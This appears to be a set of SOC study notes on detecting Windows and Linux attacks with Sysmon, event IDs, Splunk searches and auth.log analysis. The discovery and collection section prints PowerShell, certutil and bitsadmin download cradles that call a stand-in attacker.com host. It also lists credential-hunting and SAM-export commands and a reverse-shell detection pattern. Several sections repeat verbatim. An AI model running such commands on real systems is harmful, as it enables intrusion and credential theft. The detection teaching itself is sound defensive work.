---

### Sysmon Event IDs

#### Process Monitoring
| Event ID | Description | SOC Use Case |
|----------|-------------|-------------|
| **1** | Process creation | Full command line and parent process — much more detail than 4688 |
| **5** | Process terminated | Track process lifecycle |
| **10** | Process accessed | Detect process injection |

#### File and Registry Events
| Event ID | Description | SOC Use Case |
|----------|-------------|-------------|
| **11** | File created | Detect malware dropping files |
| **12** | Registry key created or deleted | Detect registry persistence |
| **13** | Registry value set | Detect registry modification |
| **14** | Registry key or value renamed | Detect registry tampering |

#### Network Events
| Event ID | Description | SOC Use Case |
|----------|-------------|-------------|
| **3** | Network connection | Detect C2 communication, lateral movement |
| **22** | DNS query | Detect DNS exfiltration, C2 beaconing |
| **15** | File stream created | Detect alternate data stream hiding |

---

### Windows Logging vs Sysmon Comparison
| | Windows Event Log | Sysmon |
|---|---|---|
| **Installation** | Built-in, no setup needed | Must be installed separately |
| **Process logging** | Basic (4688) — limited detail | Detailed (Event 1) — full command line, hashes |
| **Network logging** | None by default | Full connection logging (Event 3) |
| **DNS logging** | None by default | Full DNS query logging (Event 22) |
| **File logging** | None by default | File creation logging (Event 11) |
| **Registry logging** | Limited | Detailed registry change logging |
| **Recommended for SOC** | Baseline coverage | Essential for thorough detection |

---

### Critical Attack Detection by Event ID
| Attack Type | Key Event IDs to Monitor |
|-------------|--------------------------|
| **Brute Force** | 4625 (many failed logins from same IP) |
| **Password Spraying** | 4625 (many failed logins across different users) |
| **Successful Breach** | 4624 after multiple 4625 (success after failures) |
| **Lateral Movement** | 4624 with logon type 3 (network), 4769 |
| **Privilege Escalation** | 4732 (added to admin group) |
| **Persistence** | 7045 (new service), 4698 (scheduled task) |
| **Credential Dumping** | 10 (Sysmon — LSASS process accessed) |
| **Log Tampering** | 1102 (audit log cleared) |
| **C2 Communication** | Sysmon 3 (unusual outbound connection) |
| **DNS Exfiltration** | Sysmon 22 (high frequency DNS queries) |

---

### Splunk Searches for Windows Event IDs
```spl
# Detect brute force (many failed logins from same IP)
index=windows EventCode=4625
| stats count by src_ip, user
| where count > 10
| sort -count

# Detect successful login after failures (breach indicator)
index=windows EventCode=4625 OR EventCode=4624
| stats count by user, EventCode
| sort user

# Detect new admin group member added
index=windows EventCode=4732
| table _time, ComputerName, TargetUserName, SubjectUserName

# Detect new user account created
index=windows EventCode=4720
| table _time, ComputerName, TargetUserName, SubjectUserName

# Detect scheduled task creation (persistence)
index=windows EventCode=4698
| table _time, ComputerName, TaskName, SubjectUserName

# Detect audit log cleared (attacker covering tracks)
index=windows EventCode=1102
| table _time, ComputerName, SubjectUserName

# Sysmon — detect suspicious process (PowerShell from Word)
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
ParentImage="*winword.exe" Image="*powershell.exe"
| table _time, ComputerName, Image, ParentImage, CommandLine

# Sysmon — detect C2 beaconing
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=3
| stats count by DestinationIp, DestinationPort
| where count > 50
| sort -count
```

---

### Windows Logon Types Reference
| Logon Type | Description | Suspicious if... |
|------------|-------------|-----------------|
| **2** | Interactive (local keyboard) | Admin logs in remotely |
| **3** | Network (file share, etc) | Unusual source IP |
| **4** | Batch (scheduled task) | Unexpected task runs |
| **5** | Service | New unknown service starts |
| **7** | Unlock workstation | After hours unlock |
| **10** | Remote Interactive (RDP) | Unusual source IP or time |
| **11** | Cached credentials | Domain controller unreachable |
## Windows Threat Detection — Initial Access

### What is Initial Access?
Initial Access is the moment an attacker successfully enters a
target environment. It is the first phase in the MITRE ATT&CK
framework and the starting point of every attack chain.

---

### MITRE ATT&CK Initial Access Techniques
| Technique | ID | Method | How Attackers Use It |
|-----------|-----|--------|---------------------|
| **External Remote Services** | T1133 | RDP, VNC, SSH | Look for exposed services with weak or default passwords |
| **Exploit Public-Facing Application** | T1190 | Web apps | Target misconfigured or unpatched websites and applications |
| **Phishing** | T1566 | Email | Trick users into opening malicious attachments or links |
| **Removable Media** | T1091 | USB drives | Infect USB devices and leave them where users will plug them in |

---

### Two Main Categories of Initial Access
| Category | Examples | Best Detection Method |
|----------|----------|----------------------|
| **Exposed Services** | RDP, VPN, SSH, web apps | Authentication logs (4624/4625), network logs |
| **User-Driven Attacks** | Phishing, USB, LNK files | Process execution events (Sysmon Event ID 1) |

---

### Initial Access via RDP — Detection

**How attackers use RDP:**
1. Scan internet for open port 3389 (Nmap, Shodan)
2. Brute force or credential stuff the login
3. Successful login = Initial Access achieved

**Key Event IDs:**
| Event ID | Description | What to Look For |
|----------|-------------|-----------------|
| **4625** | Failed logon | Many failures from same IP = brute force |
| **4624** | Successful logon | Logon Type 10 (RDP) from unusual IP |
| **4648** | Logon with explicit credentials | Credential reuse or pass-the-hash |

**Detection signals:**
🚩 Multiple 4625 events followed by 4624 (brute force success)
🚩 4624 with Logon Type 10 (RDP) from external IP
🚩 4624 outside business hours or from unusual geography
🚩 4624 for accounts that never use RDP
🚩 RDP connection from a country not in the allowlist

**Splunk search — RDP brute force:**
```spl
index=windows EventCode=4625 LogonType=10
| stats count by src_ip, TargetUserName
| where count > 5
| sort -count
```

**Splunk search — Successful RDP after failures:**
```spl
index=windows (EventCode=4625 OR EventCode=4624) LogonType=10
| transaction TargetUserName maxspan=5m
| where eventcount > 5
| table _time, TargetUserName, src_ip
```

---

### Initial Access via Phishing — Detection

**How phishing leads to Initial Access:**
1.Attacker sends phishing email with malicious attachment
(Word macro, PDF, LNK file, ISO, ZIP)
2. User opens the attachment
3. Attachment executes a payload (PowerShell, cmd.exe)
4. Payload downloads malware or establishes reverse shell
5. Initial Access achieved

**Suspicious process chains to detect (Sysmon Event 1):**
winword.exe → powershell.exe (Word macro)
excel.exe → cmd.exe (Excel macro)
outlook.exe → wscript.exe (Email attachment)
explorer.exe → powershell.exe (LNK file click)
mshta.exe → cmd.exe (HTA file execution)

**Splunk search — Office spawning shell:**
```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=1
(ParentImage="*winword.exe" OR ParentImage="*excel.exe"
OR ParentImage="*outlook.exe")
(Image="*powershell.exe" OR Image="*cmd.exe" OR Image="*wscript.exe")
| table _time, ComputerName, ParentImage, Image, CommandLine
```

---

### Initial Access via Removable Media — Detection

**How USB attacks work:**
1. Attacker infects USB with malware (autorun, LNK files)
2. User plugs USB into corporate machine
3. Autorun executes or user clicks malicious LNK
4. Malware executes — Initial Access achieved

**Detection signals:**
🚩 New removable device connected (Event ID 6416)
🚩 Process execution from removable drive path (E:, F:, G:)
🚩 LNK file execution from USB path
🚩 Powershell or cmd.exe spawned from USB location

**Splunk search — Process from removable drive:**
```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=1
| where match(Image, "^[D-Z]:\\\\")
| table _time, ComputerName, Image, CommandLine, ParentImage
```

---

### Initial Access via Public-Facing Applications — Detection

**How web app exploitation leads to Initial Access:**
1. Attacker scans for vulnerable web apps (Nmap, Nikto, Shodan)
2. Exploits vulnerability (SQLi, RCE, file upload, deserialization)
3. Uploads web shell or executes commands
4. Initial Access achieved on the web server

**Detection signals:**
🚩 Web server spawning cmd.exe or powershell.exe (Sysmon 1)
🚩 Unusual HTTP requests in web server logs (SQLi patterns, /cmd=)
🚩 New files created in web root directory (Sysmon 11)
🚩 Outbound network connection from web server process
🚩 WAF alerts on injection attempts

---

### Initial Access Detection Summary
| Method | Primary Event IDs | Detection Tool |
|--------|------------------|----------------|
| **RDP Brute Force** | 4625, 4624 (Type 10) | Windows Security Log |
| **Phishing** | Sysmon 1 (Office → Shell) | Sysmon |
| **USB/Removable Media** | 6416, Sysmon 1 (from USB path) | Sysmon |
| **Web App Exploit** | Sysmon 1 (web server → shell), Sysmon 11 | Sysmon + WAF logs |
| **VPN/SSH Brute Force** | 4625, 4624 (Type 3) | Windows Security Log |

---

### Initial Access SOC Response Checklist
✅ Identify the initial access method (RDP, phishing, web app, USB)
✅ Find the first successful authentication or execution event
✅ Identify the compromised account or machine
✅ Check for lateral movement from the compromised host
✅ Check if attacker established persistence (Task 4698, Service 7045)
✅ Isolate the compromised host via EDR
✅ Reset credentials for the compromised account
✅ Preserve logs and memory image for forensics
✅ Document the attack timeline for incident report
✅ Escalate to L2/L3 with full findings
## Windows Threat Detection — Discovery and Collection

### Attack Phase Context
Initial Access → Discovery → Collection → Exfiltration
(get in) (look around) (grab data) (steal it)

At any point in the attack, threat actors can also:
- **Exfiltrate** stolen data to an external server
- **Download new malware** if additional tools are needed
- Note: Attackers do NOT start with all tools — they download
  only what is necessary to avoid detection

---

### Discovery vs Collection
| | Discovery | Collection |
|---|---|---|
| **Goal** | Identify the victim environment | Acquire sensitive data |
| **When** | Immediately after Initial Access | After Discovery |
| **Focus** | Users, systems, network, security tools | Files, credentials, emails, databases |
| **Detection** | Sysmon process execution (Event 1) | File access, archive creation, staging |
| **Example commands** | whoami, ipconfig, net user, tasklist | copy, compress, xcopy, 7zip |

---

### Common Discovery Commands Attackers Use
| Command | Purpose | MITRE Technique |
|---------|---------|----------------|
| `whoami` | Identify current user and privileges | T1033 |
| `whoami /priv` | List current user privileges | T1033 |
| `whoami /groups` | List group memberships | T1069 |
| `net user` | List all local users | T1087 |
| `net localgroup administrators` | List admin group members | T1069 |
| `net group /domain` | List domain groups | T1069 |
| `ipconfig /all` | Network configuration | T1016 |
| `arp -a` | ARP table — nearby hosts | T1016 |
| `netstat -ano` | Active network connections | T1049 |
| `net view` | List network shares | T1135 |
| `tasklist` | List running processes | T1057 |
| `sc query` | List running services | T1007 |
| `systeminfo` | OS and hardware details | T1082 |
| `wmic product get name` | Installed software | T1518 |
| `dir /s /b C:\Users` | Browse user directories | T1083 |
| `reg query` | Query registry keys | T1012 |

---

### Common Collection Commands Attackers Use
| Command | Purpose | MITRE Technique |
|---------|---------|----------------|
| `copy file destination` | Copy sensitive files | T1005 |
| `xcopy /s /e folder dest` | Copy entire folder tree | T1005 |
| `robocopy source dest /e` | Bulk file copying | T1005 |
| `7z a archive.zip folder` | Compress files for exfiltration | T1560 |
| `findstr /si password *.txt` | Search for passwords in files | T1552 |
| `dir /s /b *password*` | Find files with password in name | T1083 |
| `reg export HKLM\SAM sam.reg` | Export SAM registry hive | T1003 |
| `vssadmin list shadows` | Find volume shadow copies | T1003 |

---

### Discovery Detection with Sysmon
Discovery commands leave clear traces in **Sysmon Event ID 1**
(Process Creation) because they are all command-line tools.

**Suspicious discovery process chain:**
powershell.exe
↓ (Sysmon Event 3 — network connection)
Download from attacker C2
↓ (Sysmon Event 11 — file created)
New executable written to disk
↓ (Sysmon Event 1 — process created)
New malware executed

**Common download commands:**
```powershell
# PowerShell download cradles
IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/payload.ps1')
Invoke-WebRequest -Uri http://attacker.com/tool.exe -OutFile C:\tool.exe
certutil -urlcache -split -f http://attacker.com/tool.exe tool.exe
bitsadmin /transfer job http://attacker.com/tool.exe C:\tool.exe
```

**Splunk search — Suspicious download:**
```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=1
(CommandLine="*DownloadString*" OR CommandLine="*Invoke-WebRequest*"
OR CommandLine="*certutil*urlcache*" OR CommandLine="*bitsadmin*transfer*")
| table _time, ComputerName, user, CommandLine
```

---

### MITRE ATT&CK Techniques Reference
| Phase | Technique ID | Name | Example |
|-------|-------------|------|---------|
| Discovery | T1033 | System Owner/User Discovery | whoami |
| Discovery | T1057 | Process Discovery | tasklist |
| Discovery | T1082 | System Information Discovery | systeminfo |
| Discovery | T1016 | System Network Configuration | ipconfig, arp |
| Discovery | T1049 | System Network Connections | netstat |
| Discovery | T1069 | Permission Groups Discovery | net localgroup |
| Discovery | T1087 | Account Discovery | net user |
| Discovery | T1135 | Network Share Discovery | net view |
| Discovery | T1518 | Software Discovery | wmic product |
| Discovery | T1083 | File and Directory Discovery | dir /s |
| Collection | T1005 | Data from Local System | copy, xcopy |
| Collection | T1560 | Archive Collected Data | 7z, zip |
| Collection | T1552 | Unsecured Credentials | findstr password |
| Collection | T1003 | OS Credential Dumping | reg export SAM |

---

### Discovery and Collection SOC Checklist

**Common download commands:**
```powershell
# PowerShell download cradles
IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/payload.ps1')
Invoke-WebRequest -Uri http://attacker.com/tool.exe -OutFile C:\tool.exe
certutil -urlcache -split -f http://attacker.com/tool.exe tool.exe
bitsadmin /transfer job http://attacker.com/tool.exe C:\tool.exe
```

**Splunk search — Suspicious download:**
```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=1
(CommandLine="*DownloadString*" OR CommandLine="*Invoke-WebRequest*"
OR CommandLine="*certutil*urlcache*" OR CommandLine="*bitsadmin*transfer*")
| table _time, ComputerName, user, CommandLine
```

---

### MITRE ATT&CK Techniques Reference
| Phase | Technique ID | Name | Example |
|-------|-------------|------|---------|
| Discovery | T1033 | System Owner/User Discovery | whoami |
| Discovery | T1057 | Process Discovery | tasklist |
| Discovery | T1082 | System Information Discovery | systeminfo |
| Discovery | T1016 | System Network Configuration | ipconfig, arp |
| Discovery | T1049 | System Network Connections | netstat |
| Discovery | T1069 | Permission Groups Discovery | net localgroup |
| Discovery | T1087 | Account Discovery | net user |
| Discovery | T1135 | Network Share Discovery | net view |
| Discovery | T1518 | Software Discovery | wmic product |
| Discovery | T1083 | File and Directory Discovery | dir /s |
| Collection | T1005 | Data from Local System | copy, xcopy |
| Collection | T1560 | Archive Collected Data | 7z, zip |
| Collection | T1552 | Unsecured Credentials | findstr password |
| Collection | T1003 | OS Credential Dumping | reg export SAM |

---

### Discovery and Collection SOC Checklist
✅ Monitor for rapid sequence of recon commands from same host
✅ Alert on whoami, systeminfo, ipconfig in quick succession
✅ Watch for net user and net group commands from non-admin users
✅ Alert on archive creation tools (7zip, rar) on sensitive hosts
✅ Monitor for findstr or dir searching for password keywords
✅ Watch for certutil, bitsadmin or PowerShell download cradles
✅ Alert on new executable files created in temp or user directories
✅ Correlate discovery activity with recent Initial Access events
✅ Check if discovery commands ran as SYSTEM or elevated user
✅ Escalate to L2 if discovery followed immediately by Initial Access
## Windows Threat Detection — C2, Backdoors and Persistence

### Attack Phase Context
Initial Access → Discovery → Persistence → C2 → Exfiltration
(get in) (look around) (stay in) (phone home) (steal data)

Key principle: **Initial Access is the best stage to detect
and stop an attack** — once an attacker establishes persistence
and C2, detection and response become significantly harder.

---

### What is a C2 Channel?
A Command and Control (C2) channel is the secret communication
pathway between malware on a compromised host and the attacker's
server. Through C2 the attacker can:

| C2 Function | Description |
|-------------|-------------|
| **Send commands** | Tell the malware what to do next |
| **Receive output** | Get results of executed commands |
| **Download tools** | Push additional malware to the host |
| **Exfiltrate data** | Pull stolen data from the host |
| **Update malware** | Modify or upgrade the implant |

---

### Common C2 Protocols
| Protocol | Port | Why Attackers Use It |
|----------|------|---------------------|
| **HTTP/HTTPS** | 80/443 | Blends with normal web traffic |
| **DNS** | 53 | Almost always allowed, less inspected |
| **ICMP** | N/A | Ping traffic rarely blocked |
| **WebSockets** | 80/443 | Persistent connection, hard to detect |
| **SMB** | 445 | Internal lateral movement C2 |
| **Custom TCP/UDP** | Various | Encrypted, harder to identify |

---

### Common C2 Frameworks Used by Attackers
| Framework | Description |
|-----------|-------------|
| **Cobalt Strike** | Most widely used commercial C2 framework |
| **Metasploit Meterpreter** | Open source, widely known |
| **Sliver** | Open source alternative to Cobalt Strike |
| **Brute Ratel** | Commercial, designed to evade EDR |
| **Empire** | PowerShell-based C2 framework |

---

### Backdoor Types and Detection
| Backdoor Type | How it Works | Detection Method |
|---------------|-------------|-----------------|
| **Scheduled Task** | Runs malware on schedule | Event 4698, Sysmon 1 |
| **Registry Run Key** | Executes on user login | Sysmon 13 (registry set) |
| **Service** | Runs as Windows service | Event 7045 |
| **Startup Folder** | File placed in startup folder | Sysmon 11 (file create) |
| **WMI Subscription** | Triggered by system events | WMI logs |
| **DLL Hijacking** | Replaces legitimate DLL | Sysmon 7 (image load) |

---

### C2 Detection via DNS (QueryName)

DNS is one of the most abused C2 channels because it is
almost always allowed through firewalls.

**What to look for in DNS logs:**

Key principle: **Initial Access is the best stage to detect
and stop an attack** — once an attacker establishes persistence
and C2, detection and response become significantly harder.

---

### What is a C2 Channel?
A Command and Control (C2) channel is the secret communication
pathway between malware on a compromised host and the attacker's
server. Through C2 the attacker can:

| C2 Function | Description |
|-------------|-------------|
| **Send commands** | Tell the malware what to do next |
| **Receive output** | Get results of executed commands |
| **Download tools** | Push additional malware to the host |
| **Exfiltrate data** | Pull stolen data from the host |
| **Update malware** | Modify or upgrade the implant |

---

### Common C2 Protocols
| Protocol | Port | Why Attackers Use It |
|----------|------|---------------------|
| **HTTP/HTTPS** | 80/443 | Blends with normal web traffic |
| **DNS** | 53 | Almost always allowed, less inspected |
| **ICMP** | N/A | Ping traffic rarely blocked |
| **WebSockets** | 80/443 | Persistent connection, hard to detect |
| **SMB** | 445 | Internal lateral movement C2 |
| **Custom TCP/UDP** | Various | Encrypted, harder to identify |

---

### Common C2 Frameworks Used by Attackers
| Framework | Description |
|-----------|-------------|
| **Cobalt Strike** | Most widely used commercial C2 framework |
| **Metasploit Meterpreter** | Open source, widely known |
| **Sliver** | Open source alternative to Cobalt Strike |
| **Brute Ratel** | Commercial, designed to evade EDR |
| **Empire** | PowerShell-based C2 framework |

---

### Backdoor Types and Detection
| Backdoor Type | How it Works | Detection Method |
|---------------|-------------|-----------------|
| **Scheduled Task** | Runs malware on schedule | Event 4698, Sysmon 1 |
| **Registry Run Key** | Executes on user login | Sysmon 13 (registry set) |
| **Service** | Runs as Windows service | Event 7045 |
| **Startup Folder** | File placed in startup folder | Sysmon 11 (file create) |
| **WMI Subscription** | Triggered by system events | WMI logs |
| **DLL Hijacking** | Replaces legitimate DLL | Sysmon 7 (image load) |

---

### C2 Detection via DNS (QueryName)

DNS is one of the most abused C2 channels because it is
almost always allowed through firewalls.

**What to look for in DNS logs:**
QueryName = the domain name being requested by the endpoint

Suspicious QueryName patterns:
🚩 Long random-looking subdomains (DGA domains)
ex: a7f3k2m9p.attacker.com

🚩 High frequency queries to same domain
ex: beaconing every 60 seconds

🚩 Newly registered domains (less than 30 days old)

🚩 Domains with high entropy (random characters)
ex: xk3p9mf2.ru

🚩 Known C2 domains (threat intelligence feeds)

🚩 DNS queries for non-existent domains (NXDOMAIN flood)
(used in DGA malware)

**Sysmon Event 22 — DNS Query:**
Event ID: 22
QueryName: suspicious-domain.com
QueryResults: 185.220.101.45
Image: C:\Windows\System32\powershell.exe

**Splunk search — High frequency DNS beaconing:**
```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=22
| stats count by QueryName, Image
| where count > 50
| sort -count
```

**Splunk search — DGA detection (high entropy domains):**
```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=22
| eval domain_length=len(QueryName)
| where domain_length > 30
| stats count by QueryName, Image
| sort -count
```

**Splunk search — DNS from suspicious processes:**
```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=22
NOT (Image="*chrome.exe*" OR Image="*firefox.exe*"
OR Image="*svchost.exe*" OR Image="*explorer.exe*")
| table _time, ComputerName, Image, QueryName, QueryResults
```

---

### C2 Detection via Network Connections (Sysmon Event 3)

**Suspicious outbound connection patterns:**
🚩 Process making outbound connection to unknown external IP
🚩 Regular interval connections (beaconing every N seconds)
🚩 Connection from unusual process (word.exe, excel.exe)
🚩 Connection to IP on threat intelligence blocklist
🚩 Connection on non-standard port from standard process
🚩 High volume of small outbound packets (C2 polling)

**Splunk search — Unusual process making outbound connection:**
```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=3
NOT (Image="*chrome.exe*" OR Image="*firefox.exe*"
OR Image="*svchost.exe*" OR Image="*MsMpEng.exe*")
DestinationIsIpv6=false
| table _time, ComputerName, Image, DestinationIp,
DestinationPort, DestinationHostname
```

**Splunk search — C2 beaconing detection:**
```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=3
| stats count, earliest(_time) as first_seen,
latest(_time) as last_seen by DestinationIp, Image
| where count > 20
| eval duration=last_seen-first_seen
| eval avg_interval=duration/count
| sort avg_interval
```

---

### Persistence Detection

**Common persistence Event IDs:**
| Event ID | Source | Description |
|----------|--------|-------------|
| **4698** | Security | Scheduled task created |
| **4702** | Security | Scheduled task modified |
| **7045** | System | New service installed |
| **Sysmon 13** | Sysmon | Registry value set (run keys) |
| **Sysmon 11** | Sysmon | File created in startup folder |

**Common persistence registry locations:**
HKCU\Software\Microsoft\Windows\CurrentVersion\Run
HKLM\Software\Microsoft\Windows\CurrentVersion\Run
HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce
HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon

**Splunk search — New scheduled task:**
```spl
index=windows EventCode=4698
| table _time, ComputerName, SubjectUserName, TaskName, TaskContent
```

**Splunk search — Registry run key modification:**
```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
EventCode=13
(TargetObject="*\\CurrentVersion\\Run*"
OR TargetObject="*\\CurrentVersion\\RunOnce*")
| table _time, ComputerName, Image, TargetObject, Details
```

---

### C2 and Persistence SOC Checklist
✅ Monitor DNS QueryName for high frequency or high entropy domains
✅ Alert on DNS queries from unusual processes (not browsers/svchost)
✅ Check Sysmon Event 3 for outbound connections from Office/scripts
✅ Alert on regular interval connections (beaconing pattern)
✅ Check threat intelligence feeds against destination IPs/domains
✅ Monitor Event 4698 for new scheduled tasks
✅ Monitor Sysmon 13 for modifications to Run registry keys
✅ Alert on Event 7045 for new services installed
✅ Check startup folders for new files (Sysmon 11)
✅ Correlate C2 activity with previous Initial Access events
✅ Isolate host if active C2 channel confirmed
✅ Capture memory image before isolation if possible
## Linux Logging for SOC

### Key Principles
✅ Linux logs are stored in /var/log/ by default in plain text
✅ Top three SOC log sources: auth.log, app logs, runtime logs
✅ Bash history is unreliable — use auditd instead
✅ Linux logging can be chaotic — focus on key log files
✅ Forward logs to SIEM for correlation and alerting

---

### Top Three Linux Log Sources for SOC
| Priority | Log Source | Location | What it Detects |
|----------|------------|----------|----------------|
| **1** | auth.log | /var/log/auth.log | SSH brute force, sudo abuse, failed logins |
| **2** | App-specific logs | /var/log/apache2/, /var/log/nginx/ | Web attacks, SQLi, scanning |
| **3** | Runtime logs | /var/log/syslog, journald | Service failures, system changes |

---

### Linux vs Windows Logging Comparison
| | Linux | Windows |
|---|---|---|
| **Log location** | /var/log/ (plain text) | Event Viewer (binary) |
| **Auth logging** | auth.log | Event ID 4624/4625 |
| **Process logging** | auditd or Sysmon for Linux | Sysmon Event 1 |
| **Reliability** | Variable — bash history unreliable | More consistent |
| **Best tool** | auditd | Sysmon |
| **SIEM integration** | rsyslog or Filebeat | Winlogbeat or NXLog |

---

### Linux Attack Detection by Log Source
| Attack Type | Log Source | What to Look For |
|-------------|------------|-----------------|
| **SSH Brute Force** | auth.log | Many "Failed password" from same IP |
| **Successful SSH** | auth.log | "Accepted password" from unknown IP |
| **Sudo Abuse** | auth.log | Unexpected sudo usage |
| **Web Attack (SQLi/XSS)** | Apache/Nginx access.log | Suspicious URI patterns |
| **Reverse Shell** | auditd | execve of nc, bash, python |
| **Persistence** | auditd, cron | New cron job, new service |
| **Privilege Escalation** | auditd | SUID execution, sudo -l |
| **Data Exfiltration** | auditd, network logs | Large file reads or transfers |

---

### Bash History vs auditd
| | Bash History | auditd |
|---|---|---|
| **Level** | User space | Kernel level |
| **Can be disabled by user** | Yes — unset HISTFILE | No |
| **Can be cleared** | Yes — history -c | No |
| **Real-time** | No — written on session close | Yes |
| **Captures all commands** | No | Yes |
| **Recommended for SOC** | No | Yes |
## Linux Threat Detection — Initial Access

### Key Principles
✅ SSH attacks are widespread but easy to detect via auth.log
✅ Exposed services are always a risk — can lead to full compromise
✅ Phishing is less common on Linux but supply chain attacks are real
✅ Process tree analysis is the best approach for identifying
Initial Access techniques on Linux

---

### Linux Initial Access Methods
| Method | Risk Level | Detection Source |
|--------|-----------|-----------------|
| **SSH Brute Force** | High — very common | auth.log |
| **Exposed Services** | Critical — full compromise possible | auth.log, app logs, auditd |
| **Supply Chain Attack** | High — hard to detect | dpkg.log, auditd, file hashes |
| **Human-Led Attack** | Medium — requires insider or social engineering | auditd, auth.log |
| **Phishing (uncommon)** | Low on Linux servers | Process tree, auditd |

---

### SSH Attack Detection

**SSH brute force is the most common Linux Initial Access
method — easy to detect but critical to monitor.**

**What happens during SSH brute force:**
Attacker scans for port 22 (Nmap, Shodan)
↓
Tries username/password combinations (Hydra, Medusa)
↓
Many “Failed password” entries in auth.log
↓
If successful → “Accepted password” in auth.log
↓
Initial Access achieved — attacker has shell

**auth.log patterns to detect:**
```bash
# Brute force in progress
Failed password for root from 185.220.101.45 port 52341 ssh2
Failed password for root from 185.220.101.45 port 52342 ssh2
Failed password for admin from 185.220.101.45 port 52343 ssh2

# Successful login after failures
Accepted password for ubuntu from 185.220.101.45 port 52344 ssh2

# Invalid user (scanning for usernames)
Invalid user admin from 185.220.101.45 port 52341
Invalid user test from 185.220.101.45 port 52342
```

**Detection commands:**
```bash
# Count failed SSH logins by IP
grep "Failed password" /var/log/auth.log | \
grep -oP 'from \K[\d.]+' | sort | uniq -c | sort -rn

# Find successful logins
grep "Accepted" /var/log/auth.log

# Find successful login after many failures (breach)
grep -E "Failed|Accepted" /var/log/auth.log | grep "185.220.101.45"

# Find invalid username attempts (user enumeration)
grep "Invalid user" /var/log/auth.log | \
grep -oP 'from \K[\d.]+' | sort | uniq -c | sort -rn

# Find all unique IPs that attempted SSH login
grep "Failed password" /var/log/auth.log | \
grep -oP 'from \K[\d.]+' | sort -u
```

**Splunk search — SSH brute force:**
```spl
index=linux sourcetype=syslog
"Failed password"
| rex "from (?P<src_ip>\d+\.\d+\.\d+\.\d+)"
| stats count by src_ip
| where count > 10
| sort -count
```

**Splunk search — Successful SSH after failures:**
```spl
index=linux sourcetype=syslog
("Failed password" OR "Accepted password")
| rex "from (?P<src_ip>\d+\.\d+\.\d+\.\d+)"
| rex "(?P<status>Failed|Accepted)"
| stats count by src_ip, status
| sort src_ip
```

---

### Exposed Services Detection

**Any service exposed to the internet is a potential
Initial Access vector — not just SSH.**

**Common exposed services and their risks:**
| Service | Port | Risk if Exposed |
|---------|------|----------------|
| SSH | 22 | Brute force, credential stuffing |
| Apache/Nginx | 80/443 | Web app exploitation, RCE |
| MySQL/PostgreSQL | 3306/5432 | SQL injection, credential brute force |
| FTP | 21 | Credential brute force, anonymous access |
| Telnet | 23 | Cleartext credential interception |
| SMB | 445 | EternalBlue, credential relay |
| Redis | 6379 | Unauthenticated access, RCE |
| Docker API | 2375 | Container escape, host compromise |
| Elasticsearch | 9200 | Unauthenticated data access |

**Check what is exposed:**
```bash
# Check all listening services
ss -tulnp

# Check which services are internet-facing
nmap -sV localhost

# Check firewall rules
iptables -L -n
ufw status verbose
```

---

### Process Tree Analysis — Best Approach for Initial Access

**Why process tree analysis works:**
Every Initial Access method leaves a unique process tree
signature. The parent-child relationship reveals HOW the
attacker got in.

**Common suspicious process trees by Initial Access method:**

| Initial Access | Parent Process | Child Process | Interpretation |
|----------------|---------------|---------------|----------------|
| **SSH brute force** | sshd | bash or sh | Direct shell from SSH |
| **Web shell** | apache2 or nginx | bash, python, sh | Web server spawning shell |
| **PHP exploit** | php-fpm | bash or python | PHP executing OS commands |
| **Cron job backdoor** | cron | bash | Persistence via cron |
| **Supply chain** | apt or dpkg | bash | Package install spawning shell |
| **Python script** | python3 | bash, curl, wget | Script executing shell commands |

**auditd process tree analysis:**
```bash
# Find all bash shells spawned by web servers
ausearch -m EXECVE | grep -A5 "apache2\|nginx\|php"

# Find processes spawned by cron
ausearch -m EXECVE | grep -B5 "crond\|cron"

# Find wget or curl executions (download cradles)
ausearch -x wget
ausearch -x curl

# Find reverse shell indicators
ausearch -m EXECVE | grep -E "nc |netcat|/bin/bash -i|python.*socket"
```

**Suspicious process chains to detect:**
apache2 → bash (web shell RCE)
nginx → python3 (web shell RCE)
php-fpm → wget (malware download)
sshd → bash → wget (post-SSH download)
cron → bash → curl (cron persistence running C2)
apt → bash (supply chain attack)

---

### Supply Chain Attack Detection on Linux

**How supply chain attacks work on Linux:**
Attacker compromises legitimate package or library
↓
Package uploaded to PyPI, npm, apt repository
↓
Admin runs: apt install package / pip install package
↓
Package executes malicious code during installation
↓
Initial Access achieved

**Detection:**
```bash
# Check recently installed packages
grep " install " /var/log/dpkg.log | tail -50

# Check pip installed packages
pip list
pip show package_name

# Verify package integrity
debsums -c package_name      # Check file integrity
sha256sum /path/to/binary    # Verify hash manually

# Check for unexpected processes after install
ps aux | grep -v "expected_processes"

# Check network connections made during install
# (use auditd to capture this)
ausearch -m SYSCALL -sc connect --start recent
```

---

### Linux Initial Access SOC Checklist
✅ Monitor auth.log for failed SSH logins in real time
✅ Alert when failed SSH logins from same IP exceed threshold
✅ Alert on successful SSH login after multiple failures
✅ Alert on SSH login from new or unknown IP addresses
✅ Audit all exposed services regularly (ss -tulnp)
✅ Check process trees for web servers spawning shells
✅ Monitor auditd for wget/curl executed after SSH login
✅ Check dpkg.log after package installations
✅ Alert on cron jobs executing shells or downloaders
✅ Verify file integrity of critical binaries after supply chain events
✅ Forward all auth.log events to SIEM for correlation
## Linux Threat Detection — Post-Exploitation

### Key Principles
✅ Hack and Forget attacks are automated and performed at scale
by botnets — they follow scripted patterns
✅ In Linux, all attack stages mostly rely on prebuilt system
commands like ls, cat, wget, curl, ssh and bash
